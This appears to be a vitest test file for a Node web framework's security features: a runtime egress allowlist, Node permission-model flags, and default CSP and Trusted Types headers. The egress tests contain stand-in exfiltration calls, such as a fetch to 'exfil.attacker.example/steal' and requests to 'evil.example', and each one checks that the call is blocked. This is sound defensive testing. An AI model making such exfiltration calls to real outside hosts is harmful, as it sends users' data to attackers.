import { describe, it, expect, afterEach } from 'vitest';
import http from 'node:http';
import { join, resolve } from 'node:path';
import { mkdirSync, mkdtempSync, realpathSync, rmSync, symlinkSync } from 'node:fs';
import { tmpdir } from 'node:os';
import {
  EgressDeniedError,
  egressDecision,
  egressHostsFromCapabilities,
  hostAllowed,
  installEgressAllowlist,
  dependencyReadPaths,
  nodePermissionArgs,
  permissionFlag,
} from './runtime-security';
import { applySecurityHeaders } from './security-headers';
import { resolveConfig, listSecurityOptOuts } from 'pledgestack-shared';

describe('ROADMAP goal 46: runtime egress allowlist', () => {
  let uninstall: (() => void) | null = null;
  afterEach(() => {
    uninstall?.();
    uninstall = null;
  });

  it('derives hosts from net:<host> capabilities; bare net means unrestricted', () => {
    expect(egressHostsFromCapabilities(['db', 'net:api.stripe.com', 'net:API.example.com'])).toEqual({
      hosts: ['api.example.com', 'api.stripe.com'],
      unrestricted: false,
    });
    expect(egressHostsFromCapabilities(['net']).unrestricted).toBe(true);
  });

  it('matches exact hosts, host:port and *.wildcards only', () => {
    const allow = ['api.stripe.com', '*.example.com', 'db.local:5432'];
    expect(hostAllowed('api.stripe.com', undefined, allow)).toBe(true);
    expect(hostAllowed('a.example.com', '443', allow)).toBe(true);
    expect(hostAllowed('example.com', '', allow)).toBe(false);
    expect(hostAllowed('db.local', 5432, allow)).toBe(true);
    expect(hostAllowed('db.local', 5433, allow)).toBe(false);
    expect(hostAllowed('api.stripe.com.evil.io', undefined, allow)).toBe(false);
    expect(hostAllowed('evilapi.stripe.com', undefined, allow)).toBe(false);
  });

  it('enforces when every grant is host-qualified, not with a bare net grant, never with unsafe.egress', () => {
    expect(egressDecision({ capabilities: ['net:api.stripe.com'] }).enforce).toBe(true);
    expect(egressDecision({ capabilities: ['net', 'net:api.stripe.com'] }).enforce).toBe(false);
    expect(egressDecision({ capabilities: ['net'], egress: { enforce: true, allow: ['x.io'] } })).toEqual({ enforce: true, allow: ['x.io'] });
    expect(egressDecision({ capabilities: ['net:a.io'], unsafe: { egress: false } }).enforce).toBe(false);
  });

  it('blocks fetch to an undeclared host before any socket opens, and allows declared ones', async () => {
    const denied: string[] = [];
    uninstall = installEgressAllowlist({ allow: ['127.0.0.1'], onDeny: (h) => denied.push(h) });
    await expect(fetch('https://exfil.attacker.example/steal')).rejects.toBeInstanceOf(EgressDeniedError);
    await expect(fetch(new Request('https://exfil.attacker.example/x'))).rejects.toThrow(/egress allowlist/);
    expect(denied).toEqual(['exfil.attacker.example']);
    // Declared host passes the guard (connection refused is fine — it got past it).
    await expect(fetch('http://127.0.0.1:9/')).rejects.not.toBeInstanceOf(EgressDeniedError);
  });

  it('blocks http.request / http.get to an undeclared host', () => {
    uninstall = installEgressAllowlist({ allow: ['api.stripe.com'] });
    expect(() => http.request('http://evil.example/')).toThrow(EgressDeniedError);
    expect(() => http.get({ hostname: 'evil.example', port: 80 })).toThrow(EgressDeniedError);
  });

  it('restores the original fetch when uninstalled', async () => {
    const orig = globalThis.fetch;
    const off = installEgressAllowlist({ allow: [] });
    expect(globalThis.fetch).not.toBe(orig);
    off();
    expect(globalThis.fetch).toBe(orig);
  });
});

describe('ROADMAP goal 47: Node permission model for pledge start', () => {
  it('picks the stable or experimental flag by Node version', () => {
    expect(permissionFlag('24.10.0')).toBe('--permission');
    expect(permissionFlag('22.13.0')).toBe('--permission');
    expect(permissionFlag('22.12.0')).toBe('--experimental-permission');
    expect(permissionFlag('20.18.0')).toBe('--experimental-permission');
    expect(permissionFlag('18.20.0')).toBeNull();
  });

  it('grants read on the app, write only on declared paths, no child processes by default', () => {
    const root = resolve('/srv/app');
    const args = nodePermissionArgs({ rootDir: root, capabilities: ['db', 'fs:write:./uploads', 'fs:read:/etc/ssl'], nodeVersionString: '24.0.0' })!;
    expect(args[0]).toBe('--permission');
    expect(args).toContain(`--allow-fs-read=${root}`);
    expect(args).toContain(`--allow-fs-write=${resolve(root, 'uploads')}`);
    expect(args).toContain(`--allow-fs-read=${resolve('/etc/ssl')}`);
    expect(args.some((a) => a.startsWith('--allow-fs-write=') && a.endsWith(root))).toBe(false);
    expect(args).not.toContain('--allow-child-process');
    expect(args).not.toContain('--allow-addons');
  });

  it('grants what is inside a folder that is not there yet, and reading where the app may write', () => {
    const root = resolve('/srv/app');
    const args = nodePermissionArgs({ rootDir: root, capabilities: ['fs:write:./data', 'fs:write:/var/lib/app/'], nodeVersionString: '24.0.0' })!;
    const outside = resolve('/var/lib/app');
    // Node takes a missing path for a file: without the second form, only `data` itself could be made.
    expect(args.filter((a) => a.startsWith('--allow-fs-write='))).toEqual([join(root, 'data'), join(root, 'data', '*'), outside, join(outside, '*')].sort().map((p) => `--allow-fs-write=${p}`));
    expect(args).toContain(`--allow-fs-read=${outside}`);
    expect(args).toContain(`--allow-fs-read=${join(outside, '*')}`);
    // Inside the app everything can be read already.
    expect(args).not.toContain(`--allow-fs-read=${join(root, 'data')}`);
  });

  it('reaches the pnpm store of another workspace the app is linked to, as one path', () => {
    const ws = mkdtempSync(join(tmpdir(), 'pledge-deps-store-'));
    try {
      const app = join(ws, 'elsewhere', 'app');
      const store = join(ws, 'workspace', 'node_modules', '.pnpm');
      const reactDom = join(store, 'react-dom@1', 'node_modules', 'react-dom');
      for (const d of [reactDom, join(store, 'react@1', 'node_modules', 'react'), join(app, 'node_modules')]) mkdirSync(d, { recursive: true });
      symlinkSync(reactDom, join(app, 'node_modules', 'react-dom'), 'junction');
      // react-dom finds react next to itself in the store.
      expect(dependencyReadPaths(app).filter((p) => p.startsWith(realpathSync(ws)))).toEqual([realpathSync(store)]);
    } finally {
      rmSync(ws, { recursive: true, force: true });
    }
  });

  it('grants read on dependencies installed outside the app (pnpm workspace links and store)', () => {
    const ws = mkdtempSync(join(tmpdir(), 'pledge-deps-'));
    try {
      const app = join(ws, 'examples', 'app');
      const store = join(ws, 'node_modules', '.pnpm', 'react@1', 'node_modules', 'react');
      const lib = join(ws, 'packages', 'lib');
      const shared = join(ws, 'packages', 'shared');
      for (const d of [store, lib, shared, join(app, 'node_modules', '@scope'), join(lib, 'node_modules')]) mkdirSync(d, { recursive: true });
      symlinkSync(store, join(app, 'node_modules', 'react'), 'junction');
      symlinkSync(lib, join(app, 'node_modules', '@scope', 'lib'), 'junction');
      symlinkSync(shared, join(lib, 'node_modules', 'shared'), 'junction');
      const paths = dependencyReadPaths(app).map((p) => realpathSync(p)).filter((p) => p.startsWith(realpathSync(ws)));
      // The workspace-root node_modules covers the pnpm store; workspace
      // packages are followed transitively; nothing outside is added.
      expect(paths).toEqual([realpathSync(join(ws, 'node_modules')), realpathSync(lib), realpathSync(shared)].sort());
      expect(paths).not.toContain(realpathSync(ws));
    } finally {
      rmSync(ws, { recursive: true, force: true });
    }
  });

  it('reaches the same paths through a symlinked app directory (macOS /var -> /private/var)', () => {
    const ws = mkdtempSync(join(tmpdir(), 'pledge-deps-link-'));
    const alias = `${ws}-alias`;
    try {
      const app = join(ws, 'app');
      const store = join(ws, 'node_modules', '.pnpm', 'react@1', 'node_modules', 'react');
      for (const d of [store, join(app, 'node_modules')]) mkdirSync(d, { recursive: true });
      symlinkSync(store, join(app, 'node_modules', 'react'), 'junction');
      symlinkSync(ws, alias, 'junction');
      const direct = dependencyReadPaths(app).filter((p) => p.startsWith(realpathSync(ws)));
      const viaLink = dependencyReadPaths(join(alias, 'app')).filter((p) => p.startsWith(realpathSync(ws)));
      // Only the workspace node_modules: the store package inside it is covered.
      expect(viaLink).toEqual([realpathSync(join(ws, 'node_modules'))]);
      expect(viaLink).toEqual(direct);
    } finally {
      rmSync(alias, { recursive: true, force: true });
      rmSync(ws, { recursive: true, force: true });
    }
  });

  it('a process grant allows child processes and workers', () => {
    const args = nodePermissionArgs({ rootDir: '/srv/app', capabilities: ['process'], nodeVersionString: '24.0.0' })!;
    expect(args).toContain('--allow-child-process');
    expect(args).toContain('--allow-worker');
  });
});

describe('ROADMAP goal 38/56/57: default CSP and privacy headers', () => {
  const config = resolveConfig({});

  it('enforces Trusted Types with the pledge policy and no third-party origins', () => {
    const h = applySecurityHeaders({}, config, false, { cspNonce: 'abc' });
    const csp = h['Content-Security-Policy'];
    expect(csp).toContain("require-trusted-types-for 'script'");
    expect(csp).toContain('trusted-types pledge;');
    expect(csp).toContain("default-src 'self'");
    expect(csp).not.toMatch(/https:/);
    expect(h['Referrer-Policy']).toBe('no-referrer');
    expect(Object.keys(h).map((k) => k.toLowerCase())).not.toContain('x-powered-by');
  });

  it('dev lists the HMR policy with allow-duplicates', () => {
    const h = applySecurityHeaders({}, config, false, { cspNonce: 'abc', trustedTypesPolicies: ['pledge', 'pledge#hmr'] });
    expect(h['Content-Security-Policy']).toContain("trusted-types pledge pledge#hmr 'allow-duplicates'");
  });

  it('adds manifest script hashes, and strict mode uses manifest style hashes for <style>', () => {
    const strict = resolveConfig({ security: 'strict' });
    const h = applySecurityHeaders({}, strict, false, {
      scriptHashes: ["'sha256-AAAA'"],
      manifestScriptHashes: ["'sha384-BBBB'"],
      styleHashes: ["'sha256-CCCC'"],
    });
    const csp = h['Content-Security-Policy'];
    expect(csp).toContain("script-src 'self' 'sha256-AAAA' 'sha384-BBBB'");
    expect(csp).toContain("style-src-elem 'self' 'sha256-CCCC'");
    expect(csp).not.toContain("style-src 'self' 'unsafe-inline'");
  });

  it('Trusted Types can only be dropped with unsafe.trustedTypes: false, which is reported (goal 51)', () => {
    const relaxed = resolveConfig({ unsafe: { trustedTypes: false } });
    const h = applySecurityHeaders({}, relaxed, false, { cspNonce: 'n' });
    expect(h['Content-Security-Policy']).not.toContain('require-trusted-types-for');
    expect(listSecurityOptOuts(relaxed)).toContain('unsafe.trustedTypes: Trusted Types are not enforced');
    expect(() => resolveConfig({ security: 'strict', unsafe: { trustedTypes: false } })).toThrow(/unsafe\.trustedTypes/);
  });
});
